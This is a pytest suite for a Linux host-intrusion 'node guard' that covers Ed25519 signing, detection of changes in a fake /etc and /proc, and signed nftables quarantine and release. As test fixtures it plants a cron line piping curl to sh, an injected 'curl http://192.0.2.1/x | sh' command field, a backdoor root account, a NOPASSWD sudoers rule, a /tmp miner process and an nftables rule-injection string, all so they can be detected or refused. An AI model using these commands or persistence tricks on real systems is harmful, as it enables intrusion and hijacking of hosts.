"""The node guard (0.8): Ed25519 against RFC 8032, the node's checks on a fake /etc and /proc,
its signed reports and the hub's strict reading of them, the signed quarantine and release (and
everything a node must refuse), and the hub's commands. Observe-only until switched on."""
import importlib.util
import json
import os
import shutil
import stat
import sys
import time

import pytest

HERE = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
REPO = os.path.dirname(HERE)
LINUX = os.name != 'nt'
pytestmark = pytest.mark.skipif(not LINUX, reason='the node guard runs on Linux')


def load(path, name):
    spec = importlib.util.spec_from_file_location(name, path)
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    return mod


@pytest.fixture
def ED():
    return load(os.path.join(HERE, 'ed25519.py'), 'ed25519_test')


# ---------------------------------------------------------------- Ed25519 (RFC 8032, section 7.1)
VECTORS = [
    ('9d61b19deffd5a60ba844af492ec2cc44449c5697b326919703bac031cae7f60',
     'd75a980182b10ab7d54bfed3c964073a0ee172f3daa62325af021a68f707511a', '',
     'e5564300c360ac729086e2cc806e828a84877f1eb8e5d974d873e065224901555fb8821590a33bacc61e39701cf9b46bd25bf5f0595bbe24655141438e7a100b'),
    ('4ccd089b28ff96da9db6c346ec114e0f5b8a319f35aba624da8cf6ed4fb8a6fb',
     '3d4017c3e843895a92b70aa74d1b7ebc9c982ccf2ec4968cc0cd55f12af4660c', '72',
     '92a009a9f0d4cab8720e820b5f642540a2b27b5416503f8fb3762223ebdb69da085ac1e43e15996e458f3613d0f11d8c387b2eaeb4302aeeb00d291612bb0c00'),
    ('c5aa8df43f9f837bedb7442f31dcb7b166d38535076f094b85ce3a2e0b4458f7',
     'fc51cd8e6218a1a38da47ed00230f0580816ed13ba3303ac5deb911548908025', 'af82',
     '6291d657deec24024827e69c3abe01a30ce548a284743a445e3680d7db5ac3ac18ff9b538d16f290ae67f760984dc6594a7c15e9716ed28dc027beceea1ec40a'),
]


@pytest.mark.parametrize('seed,pub,msg,sig', VECTORS)
def test_ed25519_matches_rfc_8032(ED, seed, pub, msg, sig):
    s, m = bytes.fromhex(seed), bytes.fromhex(msg)
    assert ED.public_key(s).hex() == pub and ED.sign(s, m).hex() == sig
    assert ED.verify(bytes.fromhex(pub), m, bytes.fromhex(sig))


def test_ed25519_refuses_anything_else(ED):
    seed = bytes.fromhex(VECTORS[0][0])
    pub, sig = ED.public_key(seed), ED.sign(seed, b'quarantine')
    assert not ED.verify(pub, b'release', sig)
    bad = bytearray(sig)
    bad[10] ^= 1
    assert not ED.verify(pub, b'quarantine', bytes(bad))
    assert not ED.verify(pub[:31], b'quarantine', sig) and not ED.verify(pub, b'quarantine', sig[:63])
    assert not ED.verify(b'\xff' * 32, b'quarantine', sig)
    high = sig[:32] + (int.from_bytes(sig[32:], 'little') + ED.L).to_bytes(32, 'little')
    assert not ED.verify(pub, b'quarantine', high)                       # malleability: S must be below L
    assert not ED.verify(None, b'x', sig)


def test_the_node_ships_the_same_ed25519_file():
    with open(os.path.join(HERE, 'ed25519.py'), 'rb') as a, open(os.path.join(REPO, 'node', 'ed25519.py'), 'rb') as b:
        assert a.read() == b.read()


def test_the_node_app_manifest_is_one_esapp_takes():
    m = json.load(open(os.path.join(REPO, 'node', 'manifest.json'), encoding='utf-8'))
    allowed = {'name', 'version', 'description', 'run', 'requirements', 'env', 'health', 'stable_after_s', 'groups', 'ports',
               'memory_max', 'cpu_quota', 'restart_sec', 'net_admin', 'apt'}
    assert set(m) <= allowed and m['name'] == 'node-guard' and m['net_admin'] is True and m['apt'] == ['nftables']
    assert all('"' not in str(v) and '\n' not in str(v) for v in m['env'].values())
    assert m['version'] == open(os.path.join(REPO, 'VERSION')).read().strip()


# ---------------------------------------------------------------- the node
@pytest.fixture
def node(tmp_path, monkeypatch):
    etc, proc, data = tmp_path / 'etc', tmp_path / 'proc', tmp_path / 'data'
    (etc / 'ssh' / 'sshd_config.d').mkdir(parents=True)
    (etc / 'sudoers.d').mkdir()
    (etc / 'cron.d').mkdir()
    (etc / 'systemd' / 'system').mkdir(parents=True)
    (etc / 'passwd').write_text('root:x:0:0::/root:/bin/bash\npi:x:1000:1000::/home/pi:/bin/bash\nwww:x:33:33::/:/usr/sbin/nologin\n')
    (etc / 'group').write_text('root:x:0:\n')
    (etc / 'sudoers').write_text('root ALL=(ALL) ALL\n')
    (etc / 'ssh' / 'sshd_config').write_text('PermitRootLogin no\nPasswordAuthentication no\nPort 22\n'
                                             'Match User x\n  PasswordAuthentication yes\n')
    (proc / 'net').mkdir(parents=True)
    (proc / 'net' / 'tcp').write_text('  sl  local_address rem_address   st\n   0: 00000000:0016 00000000:0000 0A\n')
    calls = tmp_path / 'nft-calls'
    fake = tmp_path / 'nft'
    fake.write_text('#!/bin/sh\nin=$(cat)\n{ echo "ARGS $*"; echo "$in"; echo; } >> %s\n'
                    '[ "$1" = list ] && [ -f %s/table ] && exit 0\n[ "$1" = list ] && exit 1\n'
                    'case "$in" in *"policy drop"*) touch %s/table;; *) rm -f %s/table;; esac\nexit 0\n'
                    % (calls, tmp_path, tmp_path, tmp_path))
    fake.chmod(0o755)
    for k, v in {'NODE_ETC': etc, 'NODE_PROC': proc, 'APP_DATA': data, 'NODE_NFT': fake, 'NODE_EVERY_S': '0',
                 'NODE_HUB_PUB': tmp_path / 'hub.pub', 'HEARTBEAT_HOSTS': '127.0.0.1:8883'}.items():
        monkeypatch.setenv(k, str(v))
    mod = load(os.path.join(REPO, 'node', 'run.py'), 'node_guard_test')
    mod.T = tmp_path
    mod.CALLS = calls
    return mod


def proc_add(node, pid, comm, argv0):
    d = os.path.join(node.PROC, str(pid))
    os.makedirs(d, exist_ok=True)
    open(os.path.join(d, 'comm'), 'w').write(comm + '\n')
    open(os.path.join(d, 'cmdline'), 'wb').write(argv0.encode() + b'\0--flag\0')


def reports(node):
    out = os.path.join(node.DATA, 'outbox')
    return [json.load(open(os.path.join(out, n))) for n in sorted(os.listdir(out))] if os.path.isdir(out) else []


def test_the_first_run_is_the_baseline_and_then_every_change_is_reported_once(node):
    seed = node.node_key()
    assert node.one_pass(seed, None) == []
    etc = node.ETC
    with open(os.path.join(etc, 'passwd'), 'a') as f:
        f.write('support:x:1001:1001::/home/support:/bin/bash\ntoor:x:0:0::/root:/bin/sh\n')
    open(os.path.join(etc, 'sudoers.d', 'zz-maint'), 'w').write('support ALL=(ALL) NOPASSWD:ALL\n')
    open(os.path.join(etc, 'ssh', 'sshd_config'), 'w').write('PermitRootLogin yes\nPasswordAuthentication no\nPort 22\n')
    open(os.path.join(etc, 'cron.d', 'sys-update'), 'w').write('* * * * * root curl x | sh\n')
    with open(os.path.join(node.PROC, 'net', 'tcp'), 'a') as f:
        f.write('   1: 00000000:115C 00000000:0000 0A\n')
    proc_add(node, 4242, 'xmrig', '/tmp/.x/xmrig')
    proc_add(node, 4243, 'kworker-helper', '/usr/local/bin/kworker-helper')
    found = node.one_pass(seed, None)
    kinds = sorted({e['kind'] for e in found})
    assert kinds == ['exec_tmp', 'file_change', 'kthread_name', 'miner', 'port_new', 'ssh_drift', 'sudoers', 'user_new', 'user_root']
    assert sorted(e['detail']['file'] for e in found if e['kind'] == 'file_change') == [
        '/etc/cron.d/sys-update', '/etc/passwd', '/etc/ssh/sshd_config']
    assert [e['detail']['file'] for e in found if e['kind'] == 'sudoers'] == ['/etc/sudoers.d/zz-maint']
    ssh = next(e for e in found if e['kind'] == 'ssh_drift')
    assert ssh['detail']['settings'] == 'permitrootlogin=yes'                       # the Match block was never read
    assert next(e for e in found if e['kind'] == 'port_new')['detail']['port'] == 'tcp/4444'
    assert node.one_pass(seed, None) == []                                           # once only


def test_a_report_is_signed_by_the_nodes_own_key_and_lands_in_the_outbox(node):
    seed = node.node_key()
    assert oct(os.stat(os.path.join(node.DATA, 'node.key')).st_mode & 0o777) == '0o600'
    node.one_pass(seed, None)
    open(os.path.join(node.ETC, 'group'), 'a').write('docker:x:999:pi\n')
    node.one_pass(seed, None)
    r = reports(node)[-1]
    pub = bytes.fromhex(r['key'])
    body = {k: v for k, v in r.items() if k != 'sig'}
    assert node.ed25519.verify(pub, node.canonical(body), bytes.fromhex(r['sig']))
    assert r['node'] == node.fingerprint(pub) and r['seq'] == 2 and r['events'][0]['kind'] == 'file_change'


def make_hub(ED, node, tmp_path):
    seed = os.urandom(32)
    (tmp_path / 'hub.pub').write_text(ED.public_key(seed).hex())
    return seed


def signed(ED, hub_seed, nd, action='quarantine', **over):
    me = nd.fingerprint(nd.ed25519.public_key(nd.node_key()))
    t = int(time.time())
    a = {'v': 1, 'action': action, 'node': me, 'nonce': os.urandom(16).hex(), 'issued': t, 'expires': t + 3600}
    a.update(over)
    a['sig'] = ED.sign(hub_seed, nd.canonical({k: v for k, v in a.items() if k != 'sig'})).hex()
    return a


def deliver(node, a, name=None, raw=None):
    d = os.path.join(node.DATA, 'inbox')
    os.makedirs(d, exist_ok=True)
    name = name or '%012x-%s.json' % (int(time.time() * 1000), os.urandom(3).hex())
    open(os.path.join(d, name), 'wb').write(raw if raw is not None else json.dumps(a).encode())


def test_a_quarantine_signed_by_the_hub_is_applied_and_ends_by_itself(ED, node, tmp_path, monkeypatch):
    hub = make_hub(ED, node, tmp_path)
    seed = node.node_key()
    node.one_pass(seed, node.hub_key())
    a = signed(ED, hub, node, expires=int(time.time()) + 60)
    deliver(node, a)
    ev = node.one_pass(seed, node.hub_key())
    assert [e['kind'] for e in ev] == ['quarantine_applied']
    rules = open(node.CALLS).read()
    assert 'policy drop' in rules and 'iifname "tailscale0" accept' in rules and 'ip daddr 127.0.0.1 tcp dport 8883 accept' in rules
    assert 'meta mark & 0x00ff0000 == 0x00080000 accept' in rules
    assert json.load(open(os.path.join(node.DATA, 'status.json')))['quarantine']
    os.remove(os.path.join(tmp_path, 'table'))                                     # a reboot took the table away
    node.one_pass(seed, node.hub_key())
    assert os.path.exists(os.path.join(tmp_path, 'table'))                         # put back while it lasts
    monkeypatch.setattr(node, 'now', lambda: time.time() + 120)
    ev = node.one_pass(seed, node.hub_key())
    assert [(e['kind'], e['detail']['by']) for e in ev] == [('quarantine_released', 'end time')]
    assert not os.path.exists(os.path.join(tmp_path, 'table'))


def test_a_signed_release_lifts_it(ED, node, tmp_path):
    hub = make_hub(ED, node, tmp_path)
    seed = node.node_key()
    deliver(node, signed(ED, hub, node))
    node.one_pass(seed, node.hub_key())
    deliver(node, signed(ED, hub, node, action='release', expires=int(time.time())))
    ev = node.one_pass(seed, node.hub_key())
    assert ('quarantine_released', 'hub') in [(e['kind'], e['detail'].get('by')) for e in ev]
    assert not os.path.exists(os.path.join(tmp_path, 'table'))


@pytest.mark.parametrize('case,why', [
    ('other key', 'signature does not verify with the hub key'),
    ('other node', 'for another node'),
    ('replay', 'replayed'),
    ('stale', 'not fresh'),
    ('too long', 'no end time, or longer than 7 days'),
    ('command', 'not an action of the contract (fixed fields only)'),
    ('exec', 'not a fixed action'),
    ('junk', 'not JSON'),
    ('tampered', 'signature does not verify with the hub key'),
])
def test_a_node_refuses_every_action_that_is_not_the_hubs_fresh_fixed_one(ED, node, tmp_path, case, why):
    hub = make_hub(ED, node, tmp_path)
    seed = node.node_key()
    t = int(time.time())
    raw = None
    if case == 'other key':
        a = signed(ED, os.urandom(32), node)
    elif case == 'other node':
        a = signed(ED, hub, node, node='0123456789abcdef')
    elif case == 'replay':
        a = signed(ED, hub, node)
        deliver(node, a)
        node.one_pass(seed, node.hub_key())
    elif case == 'stale':
        a = signed(ED, hub, node, issued=t - 3600, expires=t + 3600)
    elif case == 'too long':
        a = signed(ED, hub, node, expires=t + 8 * 86400)
    elif case == 'command':
        a = signed(ED, hub, node)
        a['cmd'] = 'curl http://192.0.2.1/x | sh'
    elif case == 'exec':
        a = signed(ED, hub, node, action='exec')
    elif case == 'junk':
        a, raw = None, b'{"action": "quarantine", '
    else:
        a = signed(ED, hub, node, expires=t + 60)
        a['expires'] = t + 6 * 86400
    deliver(node, a, raw=raw)
    ev = node.one_pass(seed, node.hub_key())
    refused = [e for e in ev if e['kind'] == 'action_refused']
    assert refused and refused[-1]['detail']['reason'] == why
    assert os.listdir(os.path.join(node.DATA, 'inbox')) == []
    if case != 'replay':
        assert not os.path.exists(os.path.join(tmp_path, 'table'))


def test_links_folders_and_big_files_in_the_node_inbox_are_removed_unread(ED, node, tmp_path):
    hub = make_hub(ED, node, tmp_path)
    seed = node.node_key()
    d = os.path.join(node.DATA, 'inbox')
    os.makedirs(d)
    good = tmp_path / 'good.json'
    good.write_text(json.dumps(signed(ED, hub, node)))
    os.symlink(str(good), os.path.join(d, '%012x-aaaaaa.json' % 1))
    os.makedirs(os.path.join(d, '%012x-bbbbbb.json' % 2, 'x'))
    open(os.path.join(d, '%012x-cccccc.json' % 3), 'w').write(json.dumps(signed(ED, hub, node)) + ' ' * 5000)
    ev = node.one_pass(seed, node.hub_key())
    assert [e['detail']['reason'] for e in ev if e['kind'] == 'action_refused'] == ['not JSON'] * 3
    assert os.listdir(d) == [] and good.exists() and not os.path.exists(os.path.join(tmp_path, 'table'))


def test_the_quarantine_text_takes_no_odd_interface_or_address(node):
    text = node.quarantine_rules('eth0"; flush ruleset; "', [('192.0.2.5', 8883), ('2001:db8::1', 443)])
    assert 'flush' not in text and 'iifname "tailscale0"' in text and 'ip6 daddr 2001:db8::1 tcp dport 443 accept' in text
    assert node.heartbeat_targets() == [('127.0.0.1', 8883)]


def test_the_node_health_check(node):
    seed = node.node_key()
    node.one_pass(seed, None)
    assert node.main(['--health']) == 0


# ---------------------------------------------------------------- the hub
@pytest.fixture
def hg(tmp_path, monkeypatch):
    sent = tmp_path / 'sent.txt'
    monkeypatch.setenv('HOSTGUARD_CONF', str(tmp_path / 'none.conf'))
    monkeypatch.setenv('HG_STATE_DIR', str(tmp_path / 'state'))
    monkeypatch.setenv('HG_MAIL_TO', 'ops@example.com')
    catcher = tmp_path / 'catch.py'
    catcher.write_text('import sys\n' f"open({str(sent)!r}, 'a', encoding='utf-8').write(sys.stdin.read())\n")
    monkeypatch.setenv('HG_NOTIFY_CMD', f'"{sys.executable}" "{catcher}"')
    monkeypatch.setenv('HG_SITE', 'test-host')
    monkeypatch.setenv('HG_CLOUD', 'other')
    monkeypatch.setenv('HG_PYCACHE', str(tmp_path / 'pycache'))
    monkeypatch.setenv('HG_ENV_FILE', str(tmp_path / 'env'))
    mod = load(os.path.join(HERE, 'hostguard.py'), 'hostguard')
    mod.SENT = sent
    mod.C.update({'NODE_INBOX': str(tmp_path / 'nodes' / 'inbox'), 'NODE_ACTIONS': str(tmp_path / 'nodes' / 'actions'),
                  'EVENTS_UID': str(os.getuid())})
    monkeypatch.setattr(mod, 'CONF', str(tmp_path / 'guard.conf'))
    return mod


def mailed(hg):
    return hg.SENT.read_text(encoding='utf-8') if hg.SENT.exists() else ''


def hand_over(hg, node, es_id='node-17', mutate=None):
    """What EdgeShell does: wrap each outbox report and leave it in the hub's inbox."""
    out = os.path.join(node.DATA, 'outbox')
    inbox = hg.C['NODE_INBOX']
    os.makedirs(inbox, mode=0o700, exist_ok=True)
    os.chmod(inbox, 0o700)
    for n in sorted(os.listdir(out)):
        r = json.load(open(os.path.join(out, n)))
        if mutate:
            r = mutate(r)
        open(os.path.join(inbox, n), 'w').write(json.dumps({'edgeshell_node': es_id, 'received': '2026-12-27T10:00:00Z',
                                                            'report': r}))
        os.remove(os.path.join(out, n))


def ledger_rows(hg):
    E = hg.envelope_module()
    rows = []
    for d in E.ledger_days(hg):
        rows += E.ledger_lines(hg, d, 0)[1]
    return rows


def finding(node, seed):
    node.one_pass(seed, None)
    proc_add(node, 777, 'xmrig', '/tmp/xmrig')
    node.one_pass(seed, None)


def test_nothing_is_read_until_the_node_guard_is_switched_on(hg, node):
    seed = node.node_key()
    finding(node, seed)
    hand_over(hg, node)
    before = sorted(os.listdir(hg.C['NODE_INBOX']))
    hg.envelope_module().run(hg)
    assert before and sorted(os.listdir(hg.C['NODE_INBOX'])) == before and hg.DEFAULTS['NODE_GUARD'] == '0'
    assert hg.DEFAULTS['NODE_QUARANTINE'] == '0'


def test_a_nodes_findings_reach_the_ledger_and_the_rules_recommend_a_quarantine(hg, node):
    hg.C.update({'NODE_GUARD': '1', 'RULES': '1'})
    hg.envelope_module().rules_step(hg, {})
    seed = node.node_key()
    finding(node, seed)
    hand_over(hg, node)
    hg.envelope_module().run(hg)
    rows = [r for r in ledger_rows(hg) if r['src'] == 'node']
    fp = node.fingerprint(node.ed25519.public_key(seed))
    assert {r['kind'] for r in rows} >= {'exec_tmp', 'miner'} and all(r['node'] == fp and r['edgeshell'] == 'node-17' for r in rows)
    text = mailed(hg)
    assert 'HG-035' in text and f'hostguard nodes quarantine {fp}' in text
    nodes = hg.load('nodes.json')
    assert nodes[fp]['trusted'] and nodes[fp]['seq'] == 2 and os.listdir(hg.C['NODE_INBOX']) == []


@pytest.mark.parametrize('attack,reason', [
    ('tampered', 'the signature does not verify with the node key'),
    ('replay', 'replayed or old report'),
    ('wrong fingerprint', 'the fingerprint is not of this key'),
    ('extra field', 'not a report of the contract'),
])
def test_the_hub_refuses_forged_replayed_and_odd_reports(hg, node, attack, reason):
    hg.C['NODE_GUARD'] = '1'
    seed = node.node_key()
    finding(node, seed)
    if attack == 'replay':
        out = os.path.join(node.DATA, 'outbox')
        keep = {n: open(os.path.join(out, n)).read() for n in os.listdir(out)}
        hand_over(hg, node)
        hg.envelope_module().run(hg)
        for n, body in keep.items():
            open(os.path.join(out, n), 'w').write(body)
        mutate = None
    elif attack == 'tampered':
        def mutate(r):
            r['events'] = [{'kind': 'port_new', 'detail': {'port': 'tcp/1'}}]
            return r
    elif attack == 'wrong fingerprint':
        def mutate(r):
            r['node'] = '0' * 16
            return r
    else:
        def mutate(r):
            r['cmd'] = 'id'
            return r
    hand_over(hg, node, mutate=mutate)
    hg.envelope_module().run(hg)
    refused = [r for r in ledger_rows(hg) if r['kind'] == 'report_refused']
    assert refused and refused[-1]['reason'] == reason


def test_a_second_key_for_the_same_edgeshell_node_is_not_trusted(hg, node, tmp_path):
    hg.C['NODE_GUARD'] = '1'
    seed = node.node_key()
    finding(node, seed)
    hand_over(hg, node)
    hg.envelope_module().run(hg)
    os.remove(os.path.join(node.DATA, 'node.key'))
    os.remove(os.path.join(node.DATA, 'state.json'))
    seed2 = node.node_key()
    finding(node, seed2)
    hand_over(hg, node)
    hg.envelope_module().run(hg)
    fp2 = node.fingerprint(node.ed25519.public_key(seed2))
    assert not hg.load('nodes.json')[fp2]['trusted']
    assert ledger_rows(hg)[-1]['kind'] == 'report_refused' and 'not trusted' in ledger_rows(hg)[-1]['reason']
    assert hg.nodes_module().cli(hg, ['trust', fp2]) == 0 and hg.load('nodes.json')[fp2]['trusted']


def test_detail_text_from_a_node_is_cleaned_and_unknown_kinds_dropped(hg, node, ED):
    hg.C['NODE_GUARD'] = '1'
    seed = node.node_key()
    node.one_pass(seed, None)
    s = node.load_state()
    node.report(seed, [{'kind': 'user_new', 'detail': {'user': 'x\n<script>', 'extra': 'y'}}, {'kind': 'reboot', 'detail': {}}], s)
    hand_over(hg, node)
    hg.envelope_module().run(hg)
    rows = [r for r in ledger_rows(hg) if r['src'] == 'node']
    assert [r['kind'] for r in rows] == ['user_new'] and rows[0]['user'] == 'xscript' and 'extra' not in rows[0]


def test_hub_commands_on_quarantine_release_and_package(hg, node, tmp_path, ED):
    N = hg.nodes_module()
    assert N.cli(hg, ['on']) == 0
    info = os.stat(hg.C['NODE_INBOX'])
    assert stat.S_IMODE(info.st_mode) == 0o700 and info.st_uid == os.getuid() and len(hg.C['NODE_SIGNING_KEY']) == 64
    assert 'NODE_SIGNING_KEY' in (tmp_path / 'env').read_text() and 'NODE_GUARD=1' in (tmp_path / 'guard.conf').read_text()
    seed = node.node_key()
    finding(node, seed)
    hand_over(hg, node)
    hg.envelope_module().run(hg)
    fp = node.fingerprint(node.ed25519.public_key(seed))
    assert N.cli(hg, ['quarantine', fp, '--hours', '2', '--reason', 'miner']) == 2        # off by default
    hg.C['NODE_QUARANTINE'] = '1'
    assert N.cli(hg, ['quarantine', fp, '--hours', '200', '--reason', 'x']) == 2           # at most 7 days
    assert N.cli(hg, ['quarantine', fp, '--hours', '2']) == 2                              # a reason is needed
    assert N.cli(hg, ['quarantine', 'f' * 16, '--hours', '2', '--reason', 'x']) == 2       # an unknown node
    assert N.cli(hg, ['quarantine', fp, '--minutes', '30', '--reason', 'miner from /tmp']) == 0
    files = sorted(os.listdir(hg.C['NODE_ACTIONS']))
    wrap = json.load(open(os.path.join(hg.C['NODE_ACTIONS'], files[0])))
    assert wrap['edgeshell_node'] == 'node-17' and wrap['node'] == fp
    assert 'Node quarantined' in mailed(hg)
    (tmp_path / 'hub.pub').write_text(N.hub_pub(hg))                                       # the key the package carries
    deliver(node, wrap['action'])
    ev = node.one_pass(seed, node.hub_key())
    assert [e['kind'] for e in ev] == ['quarantine_applied']
    assert N.cli(hg, ['release', fp]) == 0
    rel = json.load(open(os.path.join(hg.C['NODE_ACTIONS'], sorted(os.listdir(hg.C['NODE_ACTIONS']))[-1])))['action']
    deliver(node, rel)
    assert 'quarantine_released' in [e['kind'] for e in node.one_pass(seed, node.hub_key())]
    dest = tmp_path / 'pkg'
    assert N.cli(hg, ['package', str(dest)]) == 0
    assert sorted(os.listdir(dest)) == ['ed25519.py', 'hub.pub', 'manifest.json', 'run.py']
    assert (dest / 'hub.pub').read_text().strip() == N.hub_pub(hg)
    assert N.cli(hg, ['package', str(dest)]) == 2                                          # never over a folder in use


def test_the_hub_key_never_reaches_the_export_or_the_ledger(hg, node, tmp_path):
    N = hg.nodes_module()
    N.cli(hg, ['on'])
    key = hg.C['NODE_SIGNING_KEY']
    hg.C['NODE_QUARANTINE'] = '1'
    seed = node.node_key()
    finding(node, seed)
    hand_over(hg, node)
    hg.envelope_module().run(hg)
    N.cli(hg, ['quarantine', node.fingerprint(node.ed25519.public_key(seed)), '--hours', '1', '--reason', 'x'])
    for root, _, files in os.walk(tmp_path / 'state'):
        for f in files:
            assert key not in open(os.path.join(root, f), errors='replace').read()
    assert 'NODE_SIGNING_KEY' in hg.SECRETS


def test_uninstall_and_rollback_take_the_node_folders_away():
    src = open(os.path.join(REPO, 'src', 'host_guard', 'manager.py'), encoding='utf-8').read()
    assert "'/var/lib/host-guard-nodes'" in src.split('ENVELOPE_DIRS')[1].split('\n')[0]
    assert "'node'" in src.split('RELEASE_FILES')[1].split('\n')[0]
    shutil.which('true')


# ---------------------------------------------------------------- release audit 0.8.0 (docs/audits/0.8.0.md)
def test_audit_080_the_node_pins_the_hub_key_and_refuses_another_in_a_later_package(ED, node, tmp_path):
    hub = make_hub(ED, node, tmp_path)
    seed = node.node_key()
    assert node.hub_key() == ED.public_key(hub)
    (tmp_path / 'hub.pub').write_text(ED.public_key(os.urandom(32)).hex())        # a package with another key
    assert node.hub_key() is None
    deliver(node, signed(ED, hub, node))
    ev = node.one_pass(seed, node.hub_key())
    assert [e['detail']['reason'] for e in ev if e['kind'] == 'action_refused'] == ['no hub key']
    assert json.load(open(os.path.join(node.DATA, 'status.json')))['hub_key_problem']


def test_audit_080_a_hostile_file_after_a_quarantine_never_loses_its_end_time(ED, node, tmp_path):
    hub = make_hub(ED, node, tmp_path)
    seed = node.node_key()
    a = signed(ED, hub, node)
    deliver(node, a, name='000000000001-aaaaaa.json')
    deliver(node, None, name='000000000002-bbbbbb.json', raw=b'[' * 3000)          # RecursionError in json
    node.one_pass(seed, node.hub_key())
    s = node.load_state()
    assert s['quarantine']['until'] == a['expires'] and a['nonce'] in s['nonces']
    deliver(node, a)
    ev = node.one_pass(seed, node.hub_key())
    assert [e['detail']['reason'] for e in ev if e['kind'] == 'action_refused'] == ['replayed']


def test_audit_080_the_table_ends_by_itself_even_without_the_node_guard(node):
    text = node.quarantine_rules('tailscale0', [], until=1798300000)
    assert text.count('meta time >= 1798300000 accept') == 3                        # input, output, forward
    assert 'udp dport 123 accept' in text and 'udp dport { 67, 68 } accept' in text and 'nd-neighbor-solicit' in text


def test_audit_080_vpn_allow_keeps_the_quarantined_node_off_the_rest_of_the_tailnet(node):
    text = node.quarantine_rules('tailscale0', [], peers=['100.64.0.1/32', 'fd7a:115c:a1e0::1/128'])
    assert 'iifname "tailscale0" ip saddr { 100.64.0.1/32 } accept' in text
    assert 'oifname "tailscale0" ip6 daddr { fd7a:115c:a1e0::1/128 } accept' in text
    assert 'iifname "tailscale0" accept' not in text


def test_audit_080_an_older_quarantine_cannot_cancel_a_newer_release(ED, node, tmp_path):
    hub = make_hub(ED, node, tmp_path)
    seed = node.node_key()
    t = int(time.time())
    q = signed(ED, hub, node, issued=t - 60, expires=t + 3600)
    r = signed(ED, hub, node, action='release', issued=t, expires=t)
    deliver(node, r, name='000000000001-aaaaaa.json')
    deliver(node, q, name='000000000002-bbbbbb.json')
    ev = node.one_pass(seed, node.hub_key())
    assert [e['detail']['reason'] for e in ev if e['kind'] == 'action_refused'] == ['older than an action already taken']
    assert not node.load_state().get('quarantine')


def test_audit_080_after_a_reboot_with_a_wrong_clock_the_time_left_is_counted_from_boot(ED, node, tmp_path, monkeypatch):
    hub = make_hub(ED, node, tmp_path)
    seed = node.node_key()
    deliver(node, signed(ED, hub, node, expires=int(time.time()) + 600))
    node.one_pass(seed, node.hub_key())
    real = time.time()
    monkeypatch.setattr(node, 'boot_id', lambda: 'another-boot')
    monkeypatch.setattr(node, 'now', lambda: real - 30 * 86400)                   # no RTC: the clock is a month behind
    monkeypatch.setattr(node, 'boottime', lambda: 10.0)
    node.one_pass(seed, node.hub_key())
    q = node.load_state()['quarantine']
    assert q['until_boot'] <= 10.0 + 600
    monkeypatch.setattr(node, 'boottime', lambda: 10.0 + 601)
    ev = node.one_pass(seed, node.hub_key())
    assert ('quarantine_released', 'end time') in [(e['kind'], e['detail'].get('by')) for e in ev]


def test_audit_080_a_small_order_key_never_verifies(ED):
    ident = (1).to_bytes(32, 'little')
    s = 12345
    sig = ED._compress(ED._mul(s, ED.G)) + s.to_bytes(32, 'little')
    assert not ED.verify(ident, b'anything', sig)


def test_audit_080_a_new_key_without_its_edgeshell_node_is_not_pinned_and_a_pinned_one_cannot_move(hg, node):
    hg.C['NODE_GUARD'] = '1'
    seed = node.node_key()
    finding(node, seed)
    hand_over(hg, node, es_id='')
    hg.envelope_module().run(hg)
    assert ledger_rows(hg)[-1]['reason'] == 'a new node key without its EdgeShell node is not pinned'
    node.one_pass(seed, None)
    os.utime(os.path.join(node.ETC, 'group'))
    open(os.path.join(node.ETC, 'group'), 'a').write('x:x:2000:\n')
    node.one_pass(seed, None)
    hand_over(hg, node, es_id='node-17')
    hg.envelope_module().run(hg)
    open(os.path.join(node.ETC, 'group'), 'a').write('y:x:2001:\n')
    node.one_pass(seed, None)
    hand_over(hg, node, es_id='node-99')
    hg.envelope_module().run(hg)
    assert 'claims another EdgeShell node' in ledger_rows(hg)[-1]['reason']
    fp = node.fingerprint(node.ed25519.public_key(seed))
    assert hg.load('nodes.json')[fp]['edgeshell'] == 'node-17'


def test_audit_080_old_reports_are_refused_and_forget_does_not_bring_them_back(hg, node):
    hg.C['NODE_GUARD'] = '1'
    seed = node.node_key()
    finding(node, seed)
    out = os.path.join(node.DATA, 'outbox')
    saved = {n: open(os.path.join(out, n)).read() for n in os.listdir(out)}
    hand_over(hg, node)
    hg.envelope_module().run(hg)
    fp = node.fingerprint(node.ed25519.public_key(seed))
    assert hg.nodes_module().cli(hg, ['forget', fp]) == 0
    for n, body in saved.items():
        open(os.path.join(out, n), 'w').write(body)
    hand_over(hg, node)
    hg.envelope_module().run(hg)
    assert [r['reason'] for r in ledger_rows(hg) if r['kind'] == 'report_refused'][-1] == 'replayed or old report'
    s = node.load_state()
    node.report(seed, [{'kind': 'port_new', 'detail': {'port': 'tcp/9'}}], s)
    newest = sorted(os.listdir(out))[-1]
    r = json.load(open(os.path.join(out, newest)))
    r['at'] = '2020-01-01T00:00:00Z'
    body = {k: v for k, v in r.items() if k != 'sig'}
    r['sig'] = node.ed25519.sign(seed, node.canonical(body)).hex()
    open(os.path.join(out, newest), 'w').write(json.dumps(r))
    hand_over(hg, node)
    hg.envelope_module().run(hg)
    assert ledger_rows(hg)[-1]['reason'] == 'the report is too old or from the future'


def test_audit_080_refused_reports_are_capped_per_run(hg, node):
    hg.C['NODE_GUARD'] = '1'
    inbox = hg.C['NODE_INBOX']
    os.makedirs(inbox, mode=0o700)
    for i in range(60):
        open(os.path.join(inbox, '%012x-%06x.json' % (i + 1, i)), 'w').write('{"report": {}}')
    hg.envelope_module().run(hg)
    assert len([r for r in ledger_rows(hg) if r['kind'] == 'report_refused']) == 20
    assert hg.load('envelope.json')['nodes']['refused'] == 60


def test_audit_080_package_only_into_a_new_folder(hg, tmp_path):
    N = hg.nodes_module()
    N.cli(hg, ['on'])
    existing = tmp_path / 'empty'
    existing.mkdir()
    assert N.cli(hg, ['package', str(existing)]) == 2
    dest = tmp_path / 'new'
    assert N.cli(hg, ['package', str(dest)]) == 0 and stat.S_IMODE(os.stat(dest).st_mode) == 0o700
